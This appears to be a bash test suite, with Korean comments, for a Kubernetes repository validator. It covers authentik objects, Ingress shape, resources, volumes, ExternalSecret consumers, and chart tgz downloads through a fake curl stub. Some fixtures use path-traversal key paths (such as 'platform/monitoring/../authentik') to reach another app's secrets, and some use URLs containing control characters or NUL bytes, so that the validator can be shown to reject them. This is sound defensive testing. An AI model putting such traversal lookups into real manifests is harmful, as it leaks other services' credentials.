ak_case ak-reload "$AR/ak-reload" g1 k "+[FAIL] 15.8 AK-reload — $AK_DS: 어노테이션 'reloader.stakater.com/auto'" "$AK_NO"
ak_case ak-wave "$AR/ak-wave" g1 k "+[FAIL] 15.8 AK-reload — $AK_DW: 어노테이션 'argocd.argoproj.io/sync-wave'" "$AK_NO"   # "2"
ak_case ak-bp-missing "$AR/ak-bp-missing" g1 k "+[FAIL] 15.9 AK-bp — $AK_DW: ConfigMap 'ak-bp-events'" "$AK_NO"   # CM ak-bp-events 삭제
# ⑩ 객체 정확 집합 · Ingress 꼴(단계 표식)
ak_case ak-extra-kind "$AR/ak-extra-kind" g1 k "+[FAIL] 15.10 AK-objects — $AK_L HorizontalPodAutoscaler/identity/authentik-server:" "$AK_NO"
ak_case ak-extra-secret "$AR/ak-extra-secret" g1 k "+[FAIL] 15.10 AK-objects — $AK_L Secret/identity/authentik-extra:" "$AK_NO"
ak_case ak-ns-es "$AR/ak-ns-es" g1 k "+[FAIL] 15.10 AK-objects — $AK_L ExternalSecret/monitoring/authentik-bootstrap:" "$AK_NO"   # ns monitoring
ak_case ak-ing-g1-present "$AR/ak-ok-g2" g1 k "+[FAIL] 15.10 AK-objects — $AK_ING: Ingress 단계 g1" "$AK_NO"   # 트리 = ak-ok-g2
ak_case ak-ing-g2-absent "$AR/ak-ok-g1" g2 k "+[FAIL] 15.10 AK-objects — $AK_ING: Ingress 단계 g2" "$AK_NO"   # 트리 = ak-ok-g1
ak_case ak-ing-entry "$AR/ak-ing-entry" g2 k "+[FAIL] 15.10 AK-objects — $AK_ING: 어노테이션 router.entrypoints ≠ 'websecure'" "$AK_NO"   # entrypoints 삭제
ak_case ak-ing-backend "$AR/ak-ing-backend" g2 k "+[FAIL] 15.10 AK-objects — $AK_ING: 백엔드 ≠ Service authentik-server 포트 이름 'http'" "$AK_NO"   # 포트 번호 80
ak_case ak-ing-tls "$AR/ak-ing-tls" g2 k "+[FAIL] 15.10 AK-objects — $AK_ING: spec 키 집합" "$AK_NO"   # + spec.tls
ak_case ak-ing-host "$AR/ak-ing-host" g2 k "+[FAIL] 15.10 AK-objects — $AK_ING: host" "$AK_NO"   # login.joshuatech.dev
ak_case ak-ing-paths "$AR/ak-ing-paths" g2 k "+[FAIL] 15.10 AK-objects — $AK_ING: 경로" "$AK_NO"   # + /api
ak_case ak-ing-class "$AR/ak-ing-class" g2 k "+[FAIL] 15.10 AK-objects — $AK_ING: ingressClassName" "$AK_NO"   # nginx
ak_case ak-ing-annot "$AR/ak-ing-annot" g2 k "+[FAIL] 15.10 AK-objects — $AK_ING: 어노테이션 키 집합" "$AK_NO"   # + router.middlewares
ak_case ak-ing-tlsopt "$AR/ak-ing-tlsopt" g2 k "+[FAIL] 15.10 AK-objects — $AK_ING: 어노테이션 키 집합" "$AK_NO"   # + router.tls.options
ak_case ak-ing-default "$AR/ak-ing-default" g2 k "+[FAIL] 15.10 AK-objects — $AK_ING: spec 키 집합" "$AK_NO"   # + spec.defaultBackend
ak_case ak-ing-rules "$AR/ak-ing-rules" g2 k "+[FAIL] 15.10 AK-objects — $AK_ING: host 규칙 2개" "$AK_NO"   # (변이) 규칙 둘(같은 host)
ak_case ak-ing-pathtype "$AR/ak-ing-pathtype" g2 k "+[FAIL] 15.10 AK-objects — $AK_ING: 경로 ≠" "$AK_NO"   # (변이) pathType Exact
ak_case ak-ing-path "$AR/ak-ing-path" g2 k "+[FAIL] 15.10 AK-objects — $AK_ING: 경로 ≠" "$AK_NO"   # (하위 변이) 경로 하나 / → /api(pathType Prefix 그대로)
# ⑪ 소비자 자리(저장소 렌더 전체 — 같은 트리의 다른 디렉터리)
ak_case ak-consumer-other-dir "$AR/ak-consumer-other-dir" g1 k "+[FAIL] 15.11 AK-consumer — $AK_MON:" "$AK_NO"   # platform/authentik bootstrap_token
ak_case ak-consumer-child "$AR/ak-consumer-child" g1 k "+[FAIL] 15.11 AK-consumer — $AK_MON:" "$AK_NO"   # platform/authentik/e2e password
ak_case ak-consumer-owner "$AR/ak-consumer-owner" g1 k "+[FAIL] 15.11 AK-consumer — platform/kafka-topics (rendered) ExternalSecret/data/ak-owner-reader:" "$AK_NO"
ak_case ak-consumer-extract "$AR/ak-consumer-extract" g1 k "+[FAIL] 15.11 AK-consumer — $AK_MON: dataFrom" "$AK_NO"   # extract platform/authentik
ak_case ak-consumer-find "$AR/ak-consumer-find" g1 k "+[FAIL] 15.11 AK-consumer — $AK_MON: dataFrom" "$AK_NO"   # find path platform
ak_case ak-consumer-dotdot "$AR/ak-consumer-dotdot" g1 k "+[FAIL] 15.11 AK-consumer — $AK_MON: 키 마디" "$AK_NO"   # platform/monitoring/../authentik
ak_case ak-consumer-doubleslash "$AR/ak-consumer-doubleslash" g1 k "+[FAIL] 15.11 AK-consumer — $AK_MON: 키 마디" "$AK_NO"   # platform//authentik
ak_case ak-consumer-extract-child "$AR/ak-consumer-extract-child" g1 k "+[FAIL] 15.11 AK-consumer — $AK_MON: dataFrom" "$AK_NO"   # extract platform/authentik/e2e
ak_case ak-consumer-ok "$AR/ak-consumer-ok" g1 k "$AK_OK" "$AK_NOF"   # platform/cnpg-databases ES pg-main-authentik-owner(라이브 꼴)
ak_case ak-consumer-other-store "$AR/ak-consumer-other-store" g1 k "$AK_OK" "$AK_NOF" \
  "-[FAIL] 15.11 AK-consumer — platform/cnpg-databases (rendered): yq 추출 실패"   # (회귀) + 다른 store(vault-data) ES 둘 — data · dataFrom extract · find(라이브 꼴)
ak_case ak-consumer-find-nopath "$AR/ak-consumer-find-nopath" g1 k "+[FAIL] 15.11 AK-consumer — $AK_MON: dataFrom find — path 없음" "$AK_NO"   # (변이) find path 없음(name.regexp만)
ak_case ak-consumer-dot "$AR/ak-consumer-dot" g1 k "+[FAIL] 15.11 AK-consumer — $AK_MON: 키 마디" "$AK_NO"   # (하위 변이) platform/monitoring/./grafana — 정규화하면 authentik 밖(ⓐ만)
# ⑫ replicas · resources · ⑬ 볼륨 · 마운트
ak_case ak-replicas "$AR/ak-replicas" g1 k "+[FAIL] 15.12 AK-res — $AK_DS: replicas" "$AK_NO"   # vd
ak_case ak-res-req "$AR/ak-res-req" g1 k "+[FAIL] 15.12 AK-res — $AK_DW: 컨테이너 'worker' resources.requests" "$AK_NO"   # memory 256Mi
ak_case ak-res-cpulimit "$AR/ak-res-cpulimit" g1 k "+[FAIL] 15.12 AK-res — $AK_DS: 컨테이너 'server' CPU limit" "$AK_NO"   # vi — 500m
ak_case ak-res-limit "$AR/ak-res-limit" g1 k "+[FAIL] 15.12 AK-res — $AK_DW: 컨테이너 'worker' resources.limits" "$AK_NO"   # memory 2Gi
ak_case ak-res-req-extra "$AR/ak-res-req-extra" g1 k "+[FAIL] 15.12 AK-res — $AK_DW: 컨테이너 'worker' resources.requests" \
  "$AK_NO"   # (하위 변이) requests + ephemeral-storage 1Gi(cpu · memory 그대로) — 키 = 정확히 {cpu, memory}
ak_case ak-res-limit-extra "$AR/ak-res-limit-extra" g1 k "+[FAIL] 15.12 AK-res — $AK_DW: 컨테이너 'worker' resources.limits" \
  "$AK_NO"   # (하위 변이) limits + ephemeral-storage 2Gi(memory 그대로) — 키 = 정확히 {memory}(cpu는 따로 FAIL)
ak_case ak-vol-projected "$AR/ak-vol-projected" g1 k "+[FAIL] 15.13 AK-vol — $AK_DS: 볼륨" "$AK_NO"   # vf — projected serviceAccountToken
ak_case ak-vol-other "$AR/ak-vol-other" g1 k "+[FAIL] 15.13 AK-vol — $AK_DW: 볼륨" "$AK_NO"   # emptyDir + /tmp
ak_case ak-mount-extra "$AR/ak-mount-extra" g1 k "+[FAIL] 15.13 AK-vol — $AK_DW: 컨테이너 'worker' 마운트" "$AK_NO" \
  "+[FAIL] 15.13 AK-vol — $AK_DW: 컨테이너 'worker' 마운트 '/etc/pg/ca.crt' subPath" \
  "+[FAIL] 15.13 AK-vol — $AK_DW: 컨테이너 'worker' 마운트 ≠ AK_MOUNTS"   # blueprints-cm-ak-bp-core → /etc/pg/ca.crt subPath · (변이) subPath · 마운트 집합 자리 단언
# 12.1 · 5.4b(기존 검사 쪽 — 같은 표식 사본으로 돈다). 12.1 · 5.4b 판정은 파일을 읽으므로 도구 없음과 무관하다 — 15 AK 줄만 도구에 따라 고른다
AK_ALLOW_15=("$AK_OK" '+chart tgz = 기록값')
if ! { command -v kustomize >/dev/null 2>&1 && command -v helm >/dev/null 2>&1; }; then AK_ALLOW_15=('+15 AK — 도구 없음'); fi
ak_case helm-src-authentik-allow helm-src/authentik-allow g1 - \
  '+[PASS] 12.1 HELM-repo — helmCharts 항목 1개 모두 허용 목록의 (이름, 저장소) 쌍 — kustomization 1개 판정(열거 밖 base 0개 포함) · 사용: platform/authentik → authentik' \
  '-[FAIL] 12.1' "${AK_ALLOW_15[@]}"   # D4-1 · D4-2 · D4-3 그대로
ak_case pol-port-authentik pol-port-authentik g1 - \
  '+[FAIL] 5.4 POL-port-values — platform/authentik/kustomization.yaml helm values .server.containerPorts.http=8000'   # D4-1에서 server.containerPorts.http 8000

# 15.0 차트 tgz 받기 — 함수 하네스(T080 빌드 2 리뷰 B1R2-2 · 설계 D5-2 15.0 (r3 — P-49) · §5-4 #2 · #10): helm · kustomize · 네트워크 없이 15.0의 URL · 응답 판정
#   (https만 · 제어 문자 · 상대 URL 풀이 · 판 항목 정확히 하나 · urls[0] 꼴 · index · tgz 받기 종료 코드 · 받은 뒤 크기 · sha256 대조 · 고정 인자 · 임시 디렉터리 정리)과
#   kustomization helmCharts authentik 항목 수(정확히 하나)를 본다.
#   - 드라이버(tests/.tmp/ak-tgz-driver.sh — validate.sh와 같은 set -euo pipefail): validate.sh에서 함수(rel · need_tool · ak_row · crd_schema_cleanup · ak_tmp_cleanup ·
#     ak_chart_tgz — 이름 줄부터 다음 맨 앞 `}`까지) · 한 줄 함수(report · fail) · 상수 줄(AK_CHART_NAME · AK_CURL_MAX_TIME · AK_INDEX_MAX_BYTES · AK_TGZ_MAX_BYTES ·
#     YQ_SEP)을 글자 그대로 떼어 온다(고치지 않는다 — classify-*가 워크플로 run: 글자를 꺼내 돌리는 꼴). 떼어 낼 줄이 정확히 하나가 아니거나 bash -n이 실패하면
#     준비 실패 = 모든 ak-tgz-* fail_case다(이 함수들의 이름 · 경계를 바꾸면 여기를 함께 고친다).
#   - 가짜 curl(tests/.tmp/ak-tgz-bin/curl — PATH 맨 앞): 인자를 한 줄로 적고(CALL … — -o 다음 경로는 <out> · 제어 문자는 ?) 시나리오 표(<URL> TAB <응답 파일 | -> TAB
#     <종료 코드>)대로 -o 자리에 파일을 놓는다(표에 없는 URL = 종료 코드 7 — 연결 실패 흉내). --max-filesize는 흉내 내지 않는다(받은 뒤 크기 판정을 본다).
#   - repo · URL 호스트는 .invalid(RFC 2606)이고, 기록값은 시나리오 응답 파일의 sha256이다(실행 때 계산 — 고엔트로피 글자를 커밋하지 않는다).
#   - 판정 근거 = 드라이버 출력의 FAIL 줄 · TXT=[AK_TGZ_TXT] · CALL 줄(고정 인자 · 받은 URL) · NCALL(curl 호출 수 — 받지 않는 판정은 index 한 번뿐) ·
#     LEFT(임시 디렉터리 남은 수) · 종료 코드 0(set -e로 멈추지 않았다).
AKT_DIR="$TMP/ak-tgz"; AKT_BIN="$TMP/ak-tgz-bin"; AKT_DRV="$TMP/ak-tgz-driver.sh"; AKT_SHA=''
AKT_REPO='https://charts.example.invalid/sub'   # 경로가 있는 repo — 상대 경로 참조와 절대 경로 참조의 풀이가 갈린다
AKT_IDX="$AKT_REPO/index.yaml"
AKT_URL='https://dl.example.invalid/authentik-2026.8.7.tgz'
AKT_ARGS='CALL -q -fsSL --proto =https --proto-redir =https --max-time 60 --max-filesize 1048576 -o <out>'   # 설계 P-49 고정 인자(index · tgz 같은 꼴 · 상한 1 MiB)
AKT_S="[FAIL] 15.0 AK-render — kustomization.yaml helmCharts 'authentik' 2026.8.7:"
akt_build() { # 드라이버 · 가짜 curl · 응답 파일 → AKT_SHA. if 조건 안에서 부르므로 set -e가 꺼진다 — 단계마다 실패를 확인한다
  local c fn n
  mkdir -p "$AKT_DIR/tmp" "$AKT_BIN" || return 1
  {
    printf '%s\n' '#!/usr/bin/env bash' 'set -euo pipefail' 'N_FAIL=0; FAIL_LINES=(); SKIP_TOOLS=0' 'declare -A TOOL_OK=([curl]=1) TOOL_HINT=()'
    for c in AK_CHART_NAME AK_CURL_MAX_TIME AK_INDEX_MAX_BYTES AK_TGZ_MAX_BYTES YQ_SEP; do
      n=$(grep -cE "^(export )?$c=" "$VALIDATE" || true)
      [[ $n == 1 ]] || return 1
      grep -E "^(export )?$c=" "$VALIDATE"
    done
    for fn in report fail; do
      n=$(grep -cE "^$fn\(\) \{.*\}\$" "$VALIDATE" || true)
      [[ $n == 1 ]] || return 1
      grep -E "^$fn\(\) \{.*\}\$" "$VALIDATE"
    done
    for fn in rel need_tool ak_row crd_schema_cleanup ak_tmp_cleanup ak_chart_tgz; do
      n=$(grep -c "^$fn() {" "$VALIDATE" || true)
      [[ $n == 1 ]] || return 1
      awk -v s="$fn() {" 'index($0, s) == 1 { p = 1 } p { print } p && /^}/ { exit }' "$VALIDATE"
    done
    printf '%s\n' 'ROOT=$1; AK_CHART_PINS=$AKT_PINS; CRD_SCHEMA_DIR=""; AK_TMP_DIR=""; AK_TGZ_TXT=""; AK_CHART_VER=""' \
      'ak_chart_tgz "$ROOT/kustomization.yaml"' 'printf "TXT=[%s]\n" "$AK_TGZ_TXT"' \
      'left=0; for x in "$TMPDIR"/validate-ak-chart.*; do if [[ -e $x ]]; then left=$((left + 1)); fi; done; printf "LEFT=%s\n" "$left"' \
      'cat -- "$AKT_LOG"; printf "NCALL=%s\n" "$(grep -c "^CALL" "$AKT_LOG" || true)"'
  } > "$AKT_DRV" || return 1
  bash -n "$AKT_DRV" || return 1
  printf '%s\n' '#!/usr/bin/env bash' '# 가짜 curl(validate.tests.sh 「15.0 차트 tgz 받기 — 함수 하네스」 · 네트워크 0)' 'out=""; prev=""; line=CALL' \
    'for a in "$@"; do if [[ $prev == -o ]]; then out=$a; line+=" <out>"; else line+=" $a"; fi; prev=$a; done' \
    '{ printf "%s" "$line" | LC_ALL=C tr "[:cntrl:]" "?"; printf "\n"; } >> "$AKT_LOG"' \
    'tab=$(printf "\t"); url=${!#}' \
    'while IFS=$tab read -r u f rc; do' \
    '  if [[ -n $u && $u == "$url" ]]; then if [[ -n $out && $f != - ]]; then cp -- "$f" "$out" || exit 23; fi; exit "$rc"; fi' \
    'done < "$AKT_MAP"' 'exit 7' > "$AKT_BIN/curl" || return 1
  chmod +x "$AKT_BIN/curl" || return 1
  printf 'ak-tgz good\n' > "$AKT_DIR/good.tgz" || return 1
  printf 'ak-tgz other\n' > "$AKT_DIR/other.tgz" || return 1
  head -c 1048577 /dev/zero > "$AKT_DIR/big.bin" || return 1   # 설계 P-49 상한 1 MiB(1048576) + 1바이트 — index · tgz 같은 상한
  printf '{{{\n' > "$AKT_DIR/bad.yaml" || return 1
  if command -v sha256sum >/dev/null 2>&1; then AKT_SHA=$(sha256sum "$AKT_DIR/good.tgz" | cut -c1-64); else AKT_SHA=$(shasum -a 256 "$AKT_DIR/good.tgz" | cut -c1-64); fi
  [[ $AKT_SHA =~ ^[0-9a-f]{64}$ ]]
}
# akt_case <사례> <index 응답> <tgz URL> <tgz 응답 파일 | -> <tgz 종료 코드> [+있어야 | -없어야]... — 필터 밖이면 건너뜀으로 센다.
#   index 응답 = <2026.8.7 항목 수>|<urls(YAML 흐름 목록 글자 그대로)>(다른 판 2026.8.6 항목 하나를 늘 더한다) · file|<응답 파일> · rc|<종료 코드>(파일 없음).
#   앞에 two|를 붙이면 kustomization에 authentik 항목을 하나 더 둔다(releaseName authentik2).
#   kustomization = helmCharts authentik · repo AKT_REPO · version 2026.8.7 · 기록값 2026.8.7 행 = good.tgz의 sha256
akt_case() {
  local name=$1 ix=$2 turl=$3 tf=$4 trc=$5 d idx irc i out rc=0 ok=1 a two=0
  shift 5
  selected "$name" || return 0
  d="$AKT_DIR/$name"
  if [[ $ix == two\|* ]]; then two=1; ix=${ix#two|}; fi
  case $ix in
    file\|*) idx=${ix#file|}; irc=0 ;;
    rc\|*) idx=-; irc=${ix#rc|} ;;
    *) idx="$d/index.yaml"; irc=0 ;;
  esac
  if ! { mkdir -p "$d" && printf 'helmCharts:\n- name: authentik\n  repo: %s\n  version: 2026.8.7\n' "$AKT_REPO" > "$d/kustomization.yaml" \
      && { [[ $two == 0 ]] || printf -- '- name: authentik\n  repo: %s\n  version: 2026.8.7\n  releaseName: authentik2\n' "$AKT_REPO" >> "$d/kustomization.yaml"; } \
      && printf '%s\t%s\t%s\n' "$AKT_IDX" "$idx" "$irc" "$turl" "$tf" "$trc" > "$d/map.tsv" && : > "$d/curl.log"; }; then
    fail_case "$name" "시나리오 파일을 만들 수 없음($d)"; return 0
  fi
  if [[ $idx == "$d/index.yaml" ]]; then
    if ! { printf 'apiVersion: v1\nentries:\n  authentik:\n'
        for ((i = 0; i < ${ix%%|*}; i++)); do printf '  - name: authentik\n    version: 2026.8.7\n    urls: %s\n' "${ix#*|}"; done
        printf '  - name: authentik\n    version: 2026.8.6\n    urls: ["https://dl.example.invalid/authentik-2026.8.6.tgz"]\n'
      } > "$idx"; then
      fail_case "$name" "index.yaml을 만들 수 없음($idx)"; return 0
    fi
  fi
  out=$(env PATH="$AKT_BIN:$PATH" TMPDIR="$AKT_DIR/tmp" AKT_PINS="2026.8.7=$AKT_SHA" AKT_MAP="$d/map.tsv" AKT_LOG="$d/curl.log" \
        bash "$AKT_DRV" "$d" 2>&1) || rc=$?
  N=$((N + 1))
  local problems=()
  if [[ $rc != 0 ]]; then ok=0; problems+=("드라이버 exit $rc ≠ 0(set -e로 멈췄다)"); fi
  for a in "$@"; do
    case "$a" in
      +*) [[ $out == *"${a:1}"* ]] || { ok=0; problems+=("없음: ${a:1}"); } ;;
      -*) [[ $out != *"${a:1}"* ]] || { ok=0; problems+=("있으면 안 됨: ${a:1}"); } ;;
    esac
  done
  if [[ $ok == 1 ]]; then
    printf '[PASS] %s\n' "$name"
  else
    NF=$((NF + 1)); FAILED+=("$name")
    printf '[FAIL] %s\n' "$name"
    local p; for p in "${problems[@]}"; do printf '       - %s\n' "$p"; done
    printf '       --- 드라이버 출력 ---\n'
    printf '%s\n' "$out" | LC_ALL=C tr '\000-\011\013-\037' '?' | sed 's/^/       | /' || true
  fi
}
AKT_CASES=(ak-tgz-ok ak-tgz-rel ak-tgz-abspath ak-tgz-netpath ak-tgz-http ak-tgz-ctl ak-tgz-trailing-nl ak-tgz-nul ak-tgz-dup ak-tgz-none
  ak-tgz-notstr ak-tgz-index-rc ak-tgz-index-big ak-tgz-index-bad ak-tgz-rc ak-tgz-big ak-tgz-sha ak-tgz-kust-two)
if any_selected "${AKT_CASES[@]}"; then
  mkdir -p "$TMP"
  if akt_build 2>"$TMP/ak-tgz.log"; then
    # 받는 꼴(PASS) — 절대 URL · 상대 경로 참조(repo 끝에 / 하나) · 절대 경로 참조(repo의 스킴 · 호스트) · 네트워크 경로 참조(repo의 스킴) — 고정 인자 · 임시 디렉터리 0
    akt_case ak-tgz-ok "1|[\"$AKT_URL\"]" "$AKT_URL" "$AKT_DIR/good.tgz" 0 "+TXT=[chart tgz = 기록값(2026.8.7 · sha256 ${AKT_SHA:0:12}…)]" '-[FAIL]' \
      "+$AKT_ARGS $AKT_IDX" "+$AKT_ARGS $AKT_URL" '+NCALL=2' '+LEFT=0'
    akt_case ak-tgz-rel '1|["authentik-2026.8.7.tgz"]' "$AKT_REPO/authentik-2026.8.7.tgz" "$AKT_DIR/good.tgz" 0 '+TXT=[chart tgz = 기록값' '-[FAIL]' \
      "+$AKT_ARGS $AKT_REPO/authentik-2026.8.7.tgz" '+NCALL=2' '+LEFT=0'
    akt_case ak-tgz-abspath '1|["/dl/authentik-2026.8.7.tgz"]' 'https://charts.example.invalid/dl/authentik-2026.8.7.tgz' "$AKT_DIR/good.tgz" 0 \
      '+TXT=[chart tgz = 기록값' '-[FAIL]' "+$AKT_ARGS https://charts.example.invalid/dl/authentik-2026.8.7.tgz" '+NCALL=2' '+LEFT=0'
    akt_case ak-tgz-netpath '1|["//mirror.example.invalid/authentik-2026.8.7.tgz"]' 'https://mirror.example.invalid/authentik-2026.8.7.tgz' "$AKT_DIR/good.tgz" 0 \
      '+TXT=[chart tgz = 기록값' '-[FAIL]' "+$AKT_ARGS https://mirror.example.invalid/authentik-2026.8.7.tgz" '+NCALL=2' '+LEFT=0'
    # 받지 않는 URL(FAIL · curl은 index 한 번) — https 아님 · 제어 문자(가운데 \x01 · 끝 줄바꿈 · NUL — 뒤 둘은 B1R2-3: 명령 치환 · bash 변수가 떼던 글자).
    #   시나리오 표는 그 URL(또는 뗀 글자)을 받으면 PASS가 나게 good.tgz를 준다 — 판정이 빠지면 빨강이다
    akt_case ak-tgz-http '1|["http://dl.example.invalid/authentik-2026.8.7.tgz"]' 'http://dl.example.invalid/authentik-2026.8.7.tgz' "$AKT_DIR/good.tgz" 0 \
      "+$AKT_S tgz 받기 실패 — URL http://dl.example.invalid/authentik-2026.8.7.tgz 이 https://로 시작하지 않는다" '+TXT=[]' '+NCALL=1' '+LEFT=0'
    akt_case ak-tgz-ctl '1|["https://dl.example.invalid/authentik-2026.8.7\x01.tgz"]' "$AKT_URL" "$AKT_DIR/good.tgz" 0 \
      "+$AKT_S tgz 받기 실패 — URL https://dl.example.invalid/authentik-2026.8.7?.tgz 에 제어 문자" '+TXT=[]' '+NCALL=1' '+LEFT=0'
    akt_case ak-tgz-trailing-nl '1|["https://dl.example.invalid/authentik-2026.8.7.tgz\n"]' "$AKT_URL" "$AKT_DIR/good.tgz" 0 \
      "+$AKT_S tgz 받기 실패 — URL $AKT_URL? 에 제어 문자" '+TXT=[]' '+NCALL=1' '+LEFT=0'
    akt_case ak-tgz-nul '1|["https://dl.example.invalid/authentik-2026.8.7\0.tgz"]' "$AKT_URL" "$AKT_DIR/good.tgz" 0 \
      "+$AKT_S tgz 받기 실패 — URL https://dl.example.invalid/authentik-2026.8.7?.tgz 에 제어 문자" '+TXT=[]' '+NCALL=1' '+LEFT=0' '-null byte'
    # index 응답 — 판 항목 둘 · 없음 · urls[0] 문자열 아님 · 받기 실패 · 상한 초과(받은 뒤) · 판독 불가
    akt_case ak-tgz-dup "2|[\"$AKT_URL\"]" "$AKT_URL" "$AKT_DIR/good.tgz" 0 \
      "+$AKT_S tgz 받기 실패 — index.yaml($AKT_IDX)에 'authentik' 2026.8.7 항목 둘 이상" '+TXT=[]' '+NCALL=1' '+LEFT=0'
    akt_case ak-tgz-none "0|[\"$AKT_URL\"]" "$AKT_URL" "$AKT_DIR/good.tgz" 0 \
      "+$AKT_S tgz 받기 실패 — index.yaml($AKT_IDX)에 'authentik' 2026.8.7 항목 없음" '+TXT=[]' '+NCALL=1' '+LEFT=0'
    akt_case ak-tgz-notstr '1|[12345]' "$AKT_URL" "$AKT_DIR/good.tgz" 0 \
      "+$AKT_S tgz 받기 실패 — index.yaml 'authentik' 2026.8.7 항목의 urls[0]이 문자열이 아니다" '+TXT=[]' '+NCALL=1' '+LEFT=0'
    akt_case ak-tgz-index-rc 'rc|22' "$AKT_URL" "$AKT_DIR/good.tgz" 0 \
      "+$AKT_S tgz 받기 실패 — index.yaml $AKT_IDX(curl 종료 코드 22" '+TXT=[]' '+NCALL=1' '+LEFT=0'
    akt_case ak-tgz-index-big "file|$AKT_DIR/big.bin" "$AKT_URL" "$AKT_DIR/good.tgz" 0 \
      "+$AKT_S tgz 받기 실패 — index.yaml 1048577바이트 > 상한 1048576" '+TXT=[]' '+NCALL=1' '+LEFT=0'
    akt_case ak-tgz-index-bad "file|$AKT_DIR/bad.yaml" "$AKT_URL" "$AKT_DIR/good.tgz" 0 \
      "+$AKT_S tgz 받기 실패 — index.yaml 판독 실패($AKT_IDX" '+TXT=[]' '+NCALL=1' '+LEFT=0'
    # tgz 응답 — 받기 실패 · 상한 초과(받은 뒤) · sha256 다름
    akt_case ak-tgz-rc "1|[\"$AKT_URL\"]" "$AKT_URL" - 63 "+$AKT_S tgz 받기 실패 — $AKT_URL(curl 종료 코드 63" '+TXT=[]' '+NCALL=2' '+LEFT=0'
    akt_case ak-tgz-big "1|[\"$AKT_URL\"]" "$AKT_URL" "$AKT_DIR/big.bin" 0 \
      "+$AKT_S tgz 받기 실패 — $AKT_URL 1048577바이트 > 상한 1048576" '+TXT=[]' '+NCALL=2' '+LEFT=0'
    akt_case ak-tgz-sha "1|[\"$AKT_URL\"]" "$AKT_URL" "$AKT_DIR/other.tgz" 0 "+$AKT_S 차트 tgz sha256 " \
      "+≠ 기록값 $AKT_SHA(AK_CHART_PINS '2026.8.7' 행) — $AKT_URL(⓪)" '+TXT=[]' '+NCALL=2' '+LEFT=0'
    # kustomization 꼴 — helmCharts authentik 항목 둘(판을 정할 수 없다 — 받기 전에 FAIL · curl 0)
    akt_case ak-tgz-kust-two "two|1|[\"$AKT_URL\"]" "$AKT_URL" "$AKT_DIR/good.tgz" 0 \
      "+[FAIL] 15.0 AK-render — kustomization.yaml helmCharts 'authentik': 항목 2개 — 정확히 하나" '+TXT=[]' '+NCALL=0' '+LEFT=0'
  else
    akt_why=$(tr -d '\r' < "$TMP/ak-tgz.log" | tail -n 3 | tr '\n' ' ')
    for c in "${AKT_CASES[@]}"; do fail_case "$c" "15.0 함수 하네스 준비 실패(validate.sh에서 떼어 낼 줄 · 드라이버 bash -n · 응답 파일) — $akt_why"; done
  fi
else
  skip_cases "${AKT_CASES[@]}"
fi

# T082 D5-4 — 렌더 및 저장소 전체 검사, 차트 받은 바이트의 검증.
# ⑮는 Deployment가 없는 부분 트리에서도 ES target과 operator 바인딩의 소유 객체를 식별한다.
fga_test_xr_local_duplicate() {
  local root=$1 manifest clone
  case $2 in
    es) manifest=$(fga_test_es openfga-preshared "$fga_test_safe_data") || return 1 ;;
    rb) manifest='apiVersion: rbac.authorization.k8s.io/v1
kind: RoleBinding
metadata: {name: openfga-operator, namespace: identity}
roleRef: {apiGroup: rbac.authorization.k8s.io, kind: Role, name: openfga-operator}
subjects: [{kind: ServiceAccount, name: openfga-operator, namespace: identity}]' ;;
  esac
  clone=$(printf '%s\n' "$manifest" | yq '.metadata.namespace = "fixture"') || return 1
  fga_test_resource_dir "$root/platform/openfga" "$manifest
---
$clone"
}

fga_suite() {
  # 핀 표를 바꾸는 사례와 일반 사례는 같은 원본을 검사한다.
  local original=$VALIDATE VALIDATE="$TMP/validate.fga.sh"
  # D5-4 기대 집합 넓힘(같은 변이를 보는 계약 조항)은 사례 표의 기대 번호에 적는다(리뷰 cases F10).
  mkdir -p "$TMP"
  cp -- "$original" "$VALIDATE"
  source "$FIX/fga-render/cases.sh"
  fga_custom xr-local-es-ns '15' k empty fga_test_xr_local_duplicate es
  fga_custom xr-local-rb-ns '15' k empty fga_test_xr_local_duplicate rb
}
fga_suite

# --- 검사 17 MON(T098 · 계약 §validate.yml 4 「(T098) platform/monitoring 렌더(검사 17 MON)」) — 렌더 사본 + 변이(tests/.tmp/mon) · helm 사례 -------------
# 사례는 계약 ⓪–⑬마다 하나 이상이다. 렌더 사례의 트리 = tests/fixtures/mon-render/ok(k8s-monitoring 4.5.0 렌더 23 문서 — 2026-12-15 리뷰 r1 보정 · helm · 네트워크 0)의 사본
#   (tests/.tmp/mon/<사례>/) + 변이(준비 함수 mon_p_<사례> — yq -i 식 · 문서 덧붙이기 · 다른 디렉터리 파일). 한 사례에 서로 다른 객체 · 주제를 건드리는 변이를
#   여럿 넣고 변이마다 자기 FAIL 줄을 단언한다(판정 꼴: `[FAIL] 17.n MON-<이름> — platform/monitoring (rendered) <kind>/<ns>/<name>: <주제> …` — 「: 」 뒤 첫
#   낱말까지 고정). 근거는 그 단언과 음성 단언 `-[PASS] 17 MON`(그룹 PASS 줄 없음)이다 — 부분 트리라 exit 1은 근거가 아니다(무관한 검사 5.x 등도 FAIL).
#   ② 뒤쪽(ExternalSecret grafana-cloud-credentials)의 꼴은 tests/fixtures/mon-render/es(secrets/monitoring + 배달자 platform/secrets)를 함께 복사한다.
#   저장소 루트 사례(mon-root-*)는 임시 트리의 tests/에 validate.sh 사본을 넣어 그 트리를 루트로 돌린다(검사 13 rbac-root-*와 같은 방식).
#   helm 사례(mon-helm-* · mon-ver-mismatch · mon-chart-pin* · mon-root-helm-ok)는 실제 platform/monitoring의 사본을 렌더한다(helm · 네트워크 — 차트 pull · 17.0
#   tgz 대조). values 대조(② ③ ④ ⑦ ⑨ ⑪의 values 문장)는 그 사례들만 본다(렌더 사본에는 values가 없다 — 렌더 사례의 PASS 줄은 「values 대조 0」).
#   (T098 보정 2026-12-15 — 리뷰 r1) 리뷰 A · B의 변이(fo1–fo6 · mut1 · mut2 — 모노레포 .superpowers/t098/review-*)를 사례 mon-crspec · mon-cmkeys · mon-port2 ·
#   mon-podsa · mon-rbac-r1 · mon-exfil · mon-secref · mon-token-literal로, 스캐너 한 줄 블록을 mon-cfg-oneline으로, F8 · F9 빈자리를 mon-root-nohelm · mon-root-helm-ok ·
#   mon-render-fail · mon-chart-pin-norow · mon-ver-mismatch · mon-rks-zero · mon-crspec-norow로 고정한다.
MON_FIXT="$FIX/mon-render/ok"
MON_FIXES="$FIX/mon-render/es"
MON_L='platform/monitoring (rendered)'
MON_CRM="$MON_L Alloy/monitoring/k8s-monitoring-alloy-metrics"
MON_CRL="$MON_L Alloy/monitoring/k8s-monitoring-alloy-logs"
MON_DS="$MON_L DaemonSet/monitoring/k8s-monitoring-node-exporter"
MON_OP="$MON_L Deployment/monitoring/k8s-monitoring-alloy-operator"
